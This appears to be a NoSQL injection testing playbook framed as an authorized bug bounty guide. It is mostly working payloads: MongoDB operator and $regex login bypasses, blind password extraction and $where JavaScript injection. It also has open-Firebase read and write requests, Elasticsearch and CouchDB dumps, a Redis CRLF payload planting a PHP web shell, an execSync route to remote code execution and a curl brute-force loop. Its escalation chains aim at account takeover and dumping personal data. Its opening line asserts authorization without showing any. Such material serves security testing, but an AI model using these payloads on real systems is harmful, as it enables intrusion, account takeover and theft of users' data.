# NoSQL Injection — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Operator Injection** — `{"$gt":""}`, `{"$ne":""}` in JSON parameters bypass auth
2. **JavaScript Injection** — `$where` clause injection in MongoDB evaluates arbitrary JS
3. **Regex Injection** — `{"$regex":"^a"}` for blind data extraction character by character
4. **Array Parameter Injection** — `username[$ne]=x` in URL-encoded forms
5. **Aggregation Pipeline Injection** — Manipulating `$lookup`, `$group`, `$match` stages
6. **GraphQL + NoSQL** — GraphQL resolvers passing unsanitized args to NoSQL queries
7. **Object Injection** — Nested objects in JSON body interpreted as operators
8. **Type Confusion** — Sending array/object where string expected triggers different behavior
9. **Firebase Rule Bypass** — Misconfigured Firebase security rules exposing data
10. **Elasticsearch Query Injection** — Injecting into Elasticsearch Query DSL
11. **CouchDB View Injection** — Injecting into CouchDB map/reduce functions
12. **Redis Command Injection** — CRLF or protocol injection into Redis commands

## Testing Methodology

### Step 1: Identify NoSQL Parameters
```
# JSON request bodies
POST /api/login
{"username": "admin", "password": "test"}

# URL-encoded form data with bracket syntax
username=admin&password=test

# GraphQL arguments
query { user(filter: "admin") { id name } }

# API query parameters
GET /api/users?filter={"status":"active"}&sort=name

# Any search, filter, or lookup parameter
?search=test&role=admin&status=active
```

### Step 2: MongoDB Operator Injection — Authentication Bypass

**JSON body injection:**
```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}}
{"username": "admin", "password": {"$ne": "wrongpassword"}}
{"username": {"$in": ["admin", "root", "administrator"]}, "password": {"$gt": ""}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
{"username": {"$exists": true}, "password": {"$exists": true}}
```

**URL-encoded operator injection (Express.js qs parser):**
```
username=admin&password[$ne]=x
username[$ne]=invalid&password[$ne]=invalid
username[$gt]=&password[$gt]=
username[$regex]=.*&password[$regex]=.*
username[$in][]=admin&username[$in][]=root&password[$ne]=x
username[$exists]=true&password[$exists]=true
```

**Null/type confusion:**
```json
{"username": "admin", "password": null}
{"username": "admin", "password": true}
{"username": "admin", "password": []}
{"username": "admin", "password": {"$type": 2}}
```

### Step 3: Blind Data Extraction via $regex

**Extract password character by character:**
```json
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^ab"}}
{"username": "admin", "password": {"$regex": "^abc"}}
```

**Extract with character class (faster — binary search on charset):**
```json
{"username": "admin", "password": {"$regex": "^[a-m]"}}
{"username": "admin", "password": {"$regex": "^[a-g]"}}
{"username": "admin", "password": {"$regex": "^[a-d]"}}
{"username": "admin", "password": {"$regex": "^[a-b]"}}
{"username": "admin", "password": {"$regex": "^a"}}
```

**Determine password length:**
```json
{"username": "admin", "password": {"$regex": "^.{1}$"}}
{"username": "admin", "password": {"$regex": "^.{5}$"}}
{"username": "admin", "password": {"$regex": "^.{10}$"}}
{"username": "admin", "password": {"$regex": "^.{20}$"}}
```

**Extract field names (when you don't know the schema):**
```json
{"$where": "Object.keys(this).length > 3"}
{"$where": "Object.keys(this)[0].match(/^u/)"}
```

### Step 4: JavaScript Injection via $where

**MongoDB $where clause:**
```
# Authentication bypass
?search=test'; return true; var x='
?search=test' || 1==1//
?search=1'; return true; '

# Sleep-based blind injection (time-based)
?search=test'; sleep(5000); var x='
?search=1' || sleep(5000) || '

# Data exfiltration via error/timing
{"$where": "this.username == 'admin' && this.password.match(/^a/)"}
{"$where": "if(this.password.match(/^abc/)){sleep(5000)}"}

# Enumeration
{"$where": "this.role == 'admin'"}
{"$where": "this.email.match(/@company.com$/)"}
```

**Server-side JavaScript injection (mapReduce, $accumulator):**
```json
{
  "mapReduce": "users",
  "map": "function() { emit(this._id, this.password); }",
  "reduce": "function(k,v) { return v[0]; }",
  "out": "passwords"
}
```

### Step 5: Aggregation Pipeline Injection

**$lookup for cross-collection access:**
```json
[
  {"$lookup": {
    "from": "admin_users",
    "localField": "user_id",
    "foreignField": "_id",
    "as": "admin_data"
  }},
  {"$unwind": "$admin_data"},
  {"$project": {"admin_data.password": 1}}
]
```

**$group for data aggregation:**
```json
[
  {"$group": {"_id": "$role", "users": {"$push": "$username"}}},
  {"$match": {"_id": "admin"}}
]
```

**$match injection:**
```json
{"$match": {"$or": [{"role": "admin"}, {"role": {"$ne": null}}]}}
```

### Step 6: Technology-Specific Attacks

**Firebase/Firestore:**
```
# Misconfigured rules — read all documents
GET https://PROJECT.firebaseio.com/.json
GET https://PROJECT.firebaseio.com/users.json
GET https://PROJECT.firebaseio.com/users.json?orderBy="role"&equalTo="admin"

# Write if rules allow
PUT https://PROJECT.firebaseio.com/users/VICTIM_ID.json
{"role": "admin"}

# Enumerate collections
GET https://PROJECT.firebaseio.com/.json?shallow=true
```

**Elasticsearch injection:**
```json
# Query DSL injection
{"query": {"bool": {"must": [{"match_all": {}}]}}}

# Script injection (if scripting enabled)
{"query": {"script": {"script": "doc['password'].value"}}}
{"script_fields": {"password": {"script": {"source": "doc['password'].value"}}}}

# Wildcard query for enumeration
{"query": {"wildcard": {"password": {"value": "a*"}}}}

# Parameter injection in search endpoint
GET /users/_search?q=*:*
GET /users/_search?q=role:admin
```

**CouchDB:**
```
# Direct document access
GET /database/_all_docs?include_docs=true
GET /database/DOCUMENT_ID

# View injection
GET /database/_design/users/_view/by_role?key="admin"&include_docs=true

# Admin endpoints
GET /_all_dbs
GET /_config
GET /_users/_all_docs?include_docs=true
```

**Redis (via SSRF or direct access):**
```
# Command injection via CRLF
key\r\nCONFIG SET dir /var/www/html\r\nCONFIG SET dbfilename shell.php\r\nSET payload "<?php system($_GET['c']); ?>"SAVE\r\n

# Key enumeration
KEYS *
KEYS user:*
KEYS session:*
```

### Step 7: Advanced Techniques

**NoSQL injection via Content-Type switching:**
```
# Original request (form-urlencoded)
POST /login
Content-Type: application/x-www-form-urlencoded
username=admin&password=test

# Switch to JSON to enable operator syntax
POST /login
Content-Type: application/json
{"username": "admin", "password": {"$gt": ""}}
```

**Prototype pollution → NoSQL injection chain:**
```json
{"__proto__": {"role": "admin"}}
{"constructor": {"prototype": {"isAdmin": true}}}
```

**Unicode normalization bypass:**
```json
{"username": {"$regex": "admin"}, "password": {"$gt": ""}}
```

**Array injection for OR-like behavior:**
```
# If backend does: db.find({username: req.body.username})
# Sending array creates $in-like query in some ORMs
username[]=admin&username[]=root&password[$gt]=
```

**Extracting ObjectIds (MongoDB):**
```json
{"_id": {"$gt": "000000000000000000000000"}}
{"_id": {"$regex": "^[0-9a-f]{24}$"}}
```

## Escalation Chains

**NoSQL Auth Bypass → Admin Panel → Full Data Access:**
1. Bypass login with `{"$gt": ""}` operators
2. Access admin panel with elevated session
3. Export all user data, modify roles, access internal APIs

**Blind Extraction → Password Dump → Account Takeover:**
1. Use `$regex` to extract admin password character by character
2. Compile full password
3. Login as admin with real credentials

**$where Injection → Server-Side JS → RCE:**
1. Confirm `$where` injection with timing
2. Use `this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')` (if eval context allows)
3. Leverage to read files or establish reverse shell

**Firebase Rule Bypass → Data Exfiltration:**
1. Test `/.json` endpoint for open read access
2. Enumerate collections with `?shallow=true`
3. Dump sensitive documents (users, payments, PII)
4. Test write access for privilege escalation

## Tools
```bash
# NoSQLMap
nosqlmap -u http://target/login -p username,password

# Custom blind extraction script pattern
for char in {a..z} {0..9}; do
  resp=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST http://target/login \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"admin\",\"password\":{\"\$regex\":\"^${known}${char}\"}}")
  if [ "$resp" == "302" ]; then
    known="${known}${char}"
    echo "Found: $known"
  fi
done

# Firebase scanner
python3 -c "import requests; print(requests.get('https://PROJECT.firebaseio.com/.json').text[:500])"
```

## References
- NoSQL operator injection via Express.js qs parser bracket syntax
- Firebase misconfiguration exposing user data (multiple programs)
- MongoDB $where injection achieving server-side JavaScript execution
- Elasticsearch query injection in search endpoints
- Authentication bypass via Content-Type switching to JSON
- Blind NoSQL extraction via $regex (character-by-character)
